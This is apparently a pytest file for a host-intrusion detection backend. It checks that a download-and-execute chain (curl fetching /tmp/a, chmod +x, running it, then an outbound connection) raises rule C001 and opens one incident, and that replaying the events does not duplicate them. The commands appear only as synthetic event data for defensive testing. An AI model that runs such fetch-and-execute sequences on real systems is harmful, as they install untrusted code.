"""End-to-end chain detection + correlation through ingest/replay."""

from __future__ import annotations

from pathlib import Path

from fastapi.testclient import TestClient

from agent.schema import new_event
from backend.api.main import app
from backend.correlation import engine
from backend.detection.pipeline import clear_detector_cache
from backend.detection.store import query_signals

HEADERS = {"X-API-Key": "test-key"}
client = TestClient(app)


def make_c001_events() -> list[dict]:
    def proc(pid: int, ppid: int, start: float, exe: str, cmdline: str, ts: str) -> dict:
        return new_event(
            "host-c",
            "process_exec",
            ts=ts,
            source="auditd",
            process={
                "pid": pid,
                "ppid": ppid,
                "start_time": start,
                "exe": exe,
                "cmdline": cmdline,
                "user": "alice",
                "parent_exe": "/usr/sbin/sshd" if pid == 500 else "/bin/bash",
            },
        ).model_dump(mode="json")

    root = proc(500, 812, 500.0, "/bin/bash", "bash", "2026-12-14T15:00:00.000Z")
    curl = proc(501, 500, 501.0, "/usr/bin/curl", "curl http://x/a -o /tmp/a", "2026-12-14T15:00:01.000Z")
    chmod = proc(502, 500, 502.0, "/usr/bin/chmod", "chmod +x /tmp/a", "2026-12-14T15:00:02.000Z")
    payload = proc(503, 500, 503.0, "/tmp/a", "/tmp/a", "2026-12-14T15:00:03.000Z")
    net = new_event(
        "host-c",
        "net_connect",
        ts="2026-12-14T15:00:04.000Z",
        source="psutil",
        net={
            "pid": 503,
            "process_start_time": 503.0,
            "src_ip": "10.0.0.5",
            "src_port": 51000,
            "dst_ip": "8.8.8.8",
            "dst_port": 443,
            "proto": "tcp",
            "direction": "outbound",
        },
    ).model_dump(mode="json")
    return [root, curl, chmod, payload, net]


def test_ingest_chain_creates_signal_and_incident(db_path: Path) -> None:
    clear_detector_cache()
    batch = make_c001_events()
    assert client.post("/ingest", json=batch, headers=HEADERS).json()["accepted"] == 5

    signals = query_signals(layer="chain", db_path=db_path)
    assert [s["rule_id"] for s in signals] == ["C001"]
    assert len(signals[0]["evidence_event_ids"]) == 4

    incidents = engine.list_incidents(db_path=db_path)
    assert len(incidents) == 1
    incident = incidents[0]
    assert incident["host"] == "host-c"
    assert incident["tree_root"] == "host-c:500:500.000"
    assert incident["state"] == "open"
    assert any(s["layer"] == "chain" for s in incident["signals"])
    detail = engine.get_incident(incident["incident_id"], db_path=db_path)
    assert "bash(500)" in detail["lineage"]


def test_replay_chain_is_idempotent(db_path: Path) -> None:
    from agent.schema import Event
    from backend.storage import db

    events = [Event.model_validate(payload) for payload in make_c001_events()]
    db.insert_events(events, db_path)

    # Two fresh replays on a database with no prior detection both find the chain;
    # stored signals/incidents are not duplicated.
    from backend.detection.pipeline import run_detection
    from agent.config import load_config
    from backend.detection.chains import ChainDetector
    # Disable the ML layer: this test only covers chain replay idempotency and must
    # not depend on locally trained models being present.
    cfg = {**load_config(), "ml_model": "", "ml_models": []}
    events2 = db.query_event_models(db_path=db_path)
    first = run_detection(
        events2, db_path=db_path, config=cfg,
        chain_detector=ChainDetector.from_dir(cfg["chains_dir"], cfg["tree_stop_set"]),
    )
    assert first["signals"] >= 1
    assert first["incidents"] == 1
    second = run_detection(
        events2, db_path=db_path, config=cfg,
        chain_detector=ChainDetector.from_dir(cfg["chains_dir"], cfg["tree_stop_set"]),
    )
    assert second["signals"] == 0
    assert second["incidents"] == 0
    assert len(engine.list_incidents(db_path=db_path)) == 1
